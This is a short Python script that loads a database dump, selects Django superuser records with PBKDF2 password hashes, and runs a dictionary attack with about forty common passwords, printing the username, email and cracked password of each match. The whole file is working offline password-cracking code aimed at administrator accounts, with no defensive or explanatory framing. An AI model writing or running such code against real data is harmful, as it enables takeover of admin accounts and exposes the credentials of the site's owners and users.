import re,hashlib,json,base64
rows=[]
for l in open('dbdump.txt'):
    l=l.strip()
    if l.startswith('{"id":') and '"password": "pbkdf2' in l and '"is_superuser": true' in l:
        try: rows.append(json.loads(l))
        except: pass
print('superrows',len(rows),flush=True)
cands=['admin','admin123','password','password123','test','test123','test1234','Test1234','testadmin','testadmin2','admin1234','12345678','letmein','qwerty','P@ssw0rd','Password123','django','student','seller','buyer','123456789','123456','test@123','Admin@123','Admin123','Secret123','changeme','password1','abc123','welcome','testpass','Passw0rd','qwerty123','iloveyou','1234567890','Test@1234','Admin@1234','admin@test.com','testadmin2@test.com']
def check(h,pw):
    try: alg,it,salt,rest=h.split('$')
    except: return False
    dk=hashlib.pbkdf2_hmac('sha256',pw.encode(),salt.encode(),int(it))
    return base64.b64encode(dk).decode()==rest
for r in rows:
    for pw in cands:
        if check(r['password'],pw):
            print('FOUND',r['username'],r['email'],pw,flush=True); break
print('DONE',flush=True)
